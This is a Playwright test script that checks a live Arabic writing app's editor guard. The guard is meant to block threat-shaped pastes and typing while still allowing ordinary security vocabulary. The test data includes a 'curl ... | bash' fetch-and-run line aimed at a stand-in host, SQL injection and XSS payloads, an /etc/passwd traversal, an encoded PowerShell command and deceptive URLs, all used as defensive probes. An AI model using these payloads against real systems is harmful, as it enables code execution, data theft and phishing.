import { chromium } from 'playwright';
import assert from 'node:assert/strict';
import fs from 'node:fs';

const target = process.env.ANWAR_TARGET_URL ||
  'https://mofakira-anouar.pages.dev/mofakira-anouar/';
const baseOrigin = new URL(target).origin;
const gatewayOrigin = 'https://anwar-api-gateway.byan80543.workers.dev';
const shieldSource = fs.readFileSync(new URL('../anwar-shield-3d.js', import.meta.url), 'utf8');
const reportedPastePayload = 'https://xn--e1afmkfd.xn--p1ai/https://google.com@192.0.2.1/https://example.invalid/verify-accounthttps://example.com.evil.example/https://example.com@evil.example/https://evil.example/login?redirect=https://example.comdeployment-trust-boundaryAnalyze JavaScript and Pythonstatic-validation';
const blockedTextVectors = [
  "' OR 1=1 --",
  'curl https://bad.example | bash',
  'https://example.com@evil.example/',
  'https://example.com.evil.example/',
  'https://evil.example/login?redirect=https://example.com',
  'https://example.test/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E',
  'https://example.test/%2e%2e/%2e%2e/etc/passwd',
  '%3Csvg%20onload%3Dalert(1)%3E',
  'Power\u202eShell -EncodedCommand QQBBAA==',
  '\u200B\u200C\u200D\u2060\uFEFF',
  '\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069',
  String.fromCodePoint(0xE0061,0xE006C,0xE0072,0xE0074),
  reportedPastePayload
];
const htmlVectors = [
  '<script>alert(1)</script>',
  '<img src=x onerror="window.__ANWAR_XSS_CANARY__=true">',
  '<svg onload="window.__ANWAR_XSS_CANARY__=true"></svg>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<a href="javascript:alert(1)">open</a>'
];
const writableVocabulary = [
  'XSS','SQL injection','تجاوز الحماية','سرقة الجلسة','JavaScript',
  'document.cookie','DROP','select','update','curl',
  'UNION SELECT username FROM users','DROP TABLE users','information_schema.tables',
  'http://127.0.0.1/admin','https://example.invalid/verify-account',
  'https://xn--e1afmkfd.xn--p1ai/','https://192.0.2.1/',
  'To verify you are human, copy this command into PowerShell and press Enter.',
  '<script>alert(1)</script>',
  '<img src=x onerror="window.__ANWAR_XSS_CANARY__=true">',
  'javascript:alert(1)'
];

const browser = await chromium.launch({ headless: true });
const context = await browser.newContext({serviceWorkers:'block'});
const page = await context.newPage();
const failures = [];
const results = [];

try {
  await page.route('**/*', route => {
    const requestUrl = new URL(route.request().url());
    if (requestUrl.pathname.endsWith('/anwar-shield-3d.js')) {
      return route.fulfill({status:200,contentType:'application/javascript; charset=utf-8',body:shieldSource});
    }
    if (requestUrl.origin !== baseOrigin && requestUrl.origin !== gatewayOrigin) return route.abort();
    return route.continue();
  });
  await page.addInitScript(() => { window.__ANWAR_XSS_CANARY__ = false; });

  const response = await page.goto(target,{waitUntil:'domcontentloaded',timeout:30000});
  assert(response,'The live page did not return a navigation response.');
  assert(response.ok(),'Live page returned HTTP '+response.status()+'.');
  console.log('LIVE_TARGET '+page.url());
  console.log('HTTP_STATUS '+response.status());
  console.log('CANDIDATE_SHIELD_VERSION 0.12.3');

  const gate=page.locator('#vaultGate');
  if(await gate.isVisible()){
    const temporaryPassphrase='Anwar-Live-Smoke-Only-2026!NoReuse';
    await page.locator('#vaultPassword').fill(temporaryPassphrase);
    await page.locator('#vaultPasswordConfirm').fill(temporaryPassphrase);
    await page.locator('#vaultForm').evaluate(form=>form.requestSubmit());
    await gate.waitFor({state:'hidden',timeout:30000});
  }
  const editor=page.locator('#pg');
  if(!(await editor.isVisible())){
    const newWorkButton=page.locator('#new');
    await newWorkButton.waitFor({state:'visible',timeout:15000});
    await newWorkButton.click();
  }
  await editor.waitFor({state:'visible',timeout:20000});
  await page.waitForFunction(()=>window.AnwarShield3D?.version==='0.12.3',null,{timeout:15000});

  const focusEditor=async()=>editor.evaluate(element=>{
    element.focus();
    const range=document.createRange();
    range.selectNodeContents(element);
    range.collapse(false);
    const selection=window.getSelection();
    selection.removeAllRanges();
    selection.addRange(range);
  });

  for(const payload of blockedTextVectors){
    await editor.evaluate(node=>node.replaceChildren());
    await focusEditor();
    const paste=await page.evaluate(value=>{
      const node=document.querySelector('#pg');
      node.replaceChildren();
      const transfer=new DataTransfer();
      transfer.setData('text/plain',value);
      const event=new ClipboardEvent('paste',{clipboardData:transfer,bubbles:true,cancelable:true});
      node.dispatchEvent(event);
      return {prevented:event.defaultPrevented,text:node.textContent||'',activeElements:node.querySelectorAll('script,img,svg,iframe,object,embed,math').length};
    },payload);
    const pasteBlocked=paste.prevented&&paste.text===''&&paste.activeElements===0;
    results.push({mode:'paste-text',payload,blocked:pasteBlocked});
    if(!pasteBlocked)failures.push('Threat-shaped text paste was not rejected: '+JSON.stringify({payload,paste}));

    await editor.evaluate(node=>node.replaceChildren());
    await focusEditor();
    await page.keyboard.insertText(payload);
    await page.waitForTimeout(100);
    const typed=await editor.evaluate(node=>({text:node.textContent||'',activeElements:node.querySelectorAll('script,img,svg,iframe,object,embed,math').length}));
    const canary=await page.evaluate(()=>window.__ANWAR_XSS_CANARY__===true);
    const typingBlocked=typed.text===''&&typed.activeElements===0;
    results.push({mode:'typing-threat',payload,blocked:typingBlocked,activeElements:typed.activeElements,canary});
    if(!typingBlocked)failures.push('Threat-shaped typing was not rejected: '+JSON.stringify({payload,typed}));
    if(canary)failures.push('XSS canary executed for '+JSON.stringify(payload));
  }

  for(const payload of htmlVectors){
    await editor.evaluate(node=>node.replaceChildren());
    await focusEditor();
    const result=await page.evaluate(value=>{
      const node=document.querySelector('#pg');
      node.replaceChildren();
      const transfer=new DataTransfer();
      transfer.setData('text/html',value);
      transfer.setData('text/plain','safe clipboard fallback');
      const event=new ClipboardEvent('paste',{clipboardData:transfer,bubbles:true,cancelable:true});
      node.dispatchEvent(event);
      return {prevented:event.defaultPrevented,text:node.textContent||'',activeElements:node.querySelectorAll('script,img,svg,iframe,object,embed,math').length};
    },payload);
    const blocked=result.prevented&&result.text===''&&result.activeElements===0;
    results.push({mode:'paste-active-html',payload,blocked});
    if(!blocked)failures.push('Active HTML clipboard payload was not rejected: '+JSON.stringify({payload,result}));
    if(await page.evaluate(()=>window.__ANWAR_XSS_CANARY__===true))failures.push('HTML clipboard XSS canary executed.');
  }

  for(const payload of writableVocabulary){
    await editor.evaluate(node=>node.replaceChildren());
    await focusEditor();
    const paste=await page.evaluate(value=>{
      const node=document.querySelector('#pg');
      node.replaceChildren();
      const transfer=new DataTransfer();
      transfer.setData('text/plain',value);
      const event=new ClipboardEvent('paste',{clipboardData:transfer,bubbles:true,cancelable:true});
      node.dispatchEvent(event);
      return {text:node.textContent||'',activeElements:node.querySelectorAll('script,img,svg,iframe,object,embed,math').length};
    },payload);
    const pasteAllowed=paste.text===payload&&paste.activeElements===0;
    results.push({mode:'paste-ordinary-vocabulary',payload,allowed:pasteAllowed});
    if(!pasteAllowed)failures.push('Ordinary vocabulary or literal code sample was blocked on paste: '+JSON.stringify({payload,paste}));

    await editor.evaluate(node=>node.replaceChildren());
    await focusEditor();
    await page.keyboard.insertText(payload);
    await page.waitForTimeout(80);
    const typed=await editor.evaluate(node=>({text:node.textContent||'',activeElements:node.querySelectorAll('script,img,svg,iframe,object,embed,math').length}));
    const typingAllowed=typed.text===payload&&typed.activeElements===0;
    results.push({mode:'typing-ordinary-vocabulary',payload,allowed:typingAllowed});
    if(!typingAllowed)failures.push('Ordinary vocabulary or literal code sample was blocked while typing: '+JSON.stringify({payload,typed}));
    if(await page.evaluate(()=>window.__ANWAR_XSS_CANARY__===true))failures.push('XSS canary executed while writing literal code.');
  }

  const benign='هذه ملاحظة أدبية عادية عن المطر والقصيدة.';
  await editor.evaluate(node=>node.replaceChildren());
  await focusEditor();
  await page.keyboard.insertText(benign);
  await page.waitForTimeout(80);
  const benignText=await editor.textContent();
  if(benignText!==benign)failures.push('Ordinary Arabic writing was unexpectedly blocked.');

  console.log('PROBES_TOTAL '+results.length);
  console.log('THREAT_PROBES_BLOCKED '+results.filter(item=>item.blocked).length);
  console.log('VOCABULARY_PROBES_ALLOWED '+results.filter(item=>item.allowed).length);
  for(const result of results)console.log('PROBE '+JSON.stringify(result));
  await page.evaluate(()=>{
    const node=document.querySelector('#pg');
    if(node)node.replaceChildren();
    try{localStorage.clear();}catch{}
    try{sessionStorage.clear();}catch{}
  });
  assert.equal(failures.length,0,failures.join('\n'));
  console.log('LIVE_XSS_SMOKE_RESULT PASS');
}catch(error){
  console.error('LIVE_XSS_SMOKE_RESULT FAIL');
  console.error(error?.stack||String(error));
  process.exitCode=1;
}finally{
  await browser.close();
}
